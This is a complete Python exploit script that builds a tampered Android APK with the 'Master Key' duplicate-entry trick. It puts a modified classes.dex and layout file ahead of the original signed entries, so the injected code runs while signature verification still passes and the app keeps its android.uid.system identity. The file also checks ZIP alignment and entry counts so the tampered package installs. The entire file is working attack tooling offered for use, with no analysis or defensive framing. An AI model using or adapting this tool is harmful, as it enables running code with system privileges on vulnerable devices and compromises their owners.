#!/usr/bin/env python3
"""Build a patched APK with the Android Master Key duplicate-entry trick.

Runtime ZIP lookup returns the first matching entry, while JarVerifier checks
the last matching entry. Put patched classes.dex / bottom_menu.xml first and
keep the original signed copies (and META-INF) later so the platform signature
and android.uid.system stay valid. STORED entries are padded to 4-byte
alignment with a harmless ZIP extra field.
"""
import argparse
import os
import struct
import sys
import warnings
import zipfile

REQUIRED = ("classes.dex", "res/layout/bottom_menu.xml")


def _extra_for_alignment(extra, filename, compress_type, offset):
    if compress_type != zipfile.ZIP_STORED:
        return extra
    base = offset + 30 + len(filename.encode("utf-8")) + len(extra)
    pad = (-base) % 4
    if pad:
        extra = extra + struct.pack("<HH", 0xCAFE, pad) + b"\0" * pad
    return extra


def _write_entry(zout, info, payload):
    zi = zipfile.ZipInfo(info.filename, info.date_time)
    zi.compress_type = info.compress_type
    zi.external_attr = info.external_attr
    zi.create_system = info.create_system
    zi.extra = _extra_for_alignment(info.extra, info.filename, info.compress_type, zout.fp.tell())
    zout.writestr(zi, payload)


def _verify(out_apk, base_count):
    with zipfile.ZipFile(out_apk) as z, open(out_apk, "rb") as raw:
        infos = z.infolist()
        names = [i.filename for i in infos]
        if names[:2] != ["classes.dex", "res/layout/bottom_menu.xml"]:
            raise ValueError(f"unexpected leading entries: {names[:4]}")
        if len(infos) != base_count + 2:
            raise ValueError(f"expected {base_count + 2} entries, got {len(infos)}")
        if names.count("classes.dex") != 2 or names.count("res/layout/bottom_menu.xml") != 2:
            raise ValueError("duplicate entry counts are wrong")
        for info in infos:
            if info.compress_type == zipfile.ZIP_STORED:
                raw.seek(info.header_offset + 26)
                ln, el = struct.unpack("<HH", raw.read(4))
                off = info.header_offset + 30 + ln + el
                if off % 4:
                    raise ValueError(f"stored entry unaligned: {info.filename} offset={off}")
    return len(infos)


def build_patched_apk(base_apk, patched_dex_path, patched_xml_path, out_apk):
    out_apk = os.fspath(out_apk)
    with open(patched_dex_path, "rb") as f:
        dex_mod = f.read()
    with open(patched_xml_path, "rb") as f:
        xml_mod = f.read()
    with zipfile.ZipFile(base_apk) as zin:
        infos = zin.infolist()
        payloads = [zin.read(i.filename) for i in infos]
    names = [i.filename for i in infos]
    for req in REQUIRED:
        if req not in names:
            raise ValueError(f"{base_apk}: missing {req}")
    dex_info = infos[names.index("classes.dex")]
    xml_info = infos[names.index("res/layout/bottom_menu.xml")]
    orig_dex = payloads[names.index("classes.dex")]
    orig_xml = payloads[names.index("res/layout/bottom_menu.xml")]

    if dex_mod == orig_dex:
        raise ValueError("patched classes.dex is identical to original")
    if xml_mod == orig_xml:
        raise ValueError("patched bottom_menu.xml is identical to original")
    if len(xml_mod) != len(orig_xml):
        raise ValueError(f"patched bottom_menu.xml length changed: {len(orig_xml)} -> {len(xml_mod)}")

    tmp = out_apk + ".tmp"
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", UserWarning)
        with zipfile.ZipFile(tmp, "w") as zout:
            _write_entry(zout, dex_info, dex_mod)
            _write_entry(zout, xml_info, xml_mod)
            for info, payload in zip(infos, payloads):
                _write_entry(zout, info, payload)
    entries = _verify(tmp, len(infos))
    os.replace(tmp, out_apk)
    return {"entries": entries, "size": os.path.getsize(out_apk)}


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("base_apk")
    ap.add_argument("patched_dex")
    ap.add_argument("patched_xml")
    ap.add_argument("out_apk")
    args = ap.parse_args(argv)
    stats = build_patched_apk(args.base_apk, args.patched_dex, args.patched_xml, args.out_apk)
    print(f"built {args.out_apk}: {stats['entries']} entries, {stats['size']} bytes")
    return 0


if __name__ == "__main__":
    sys.exit(main())
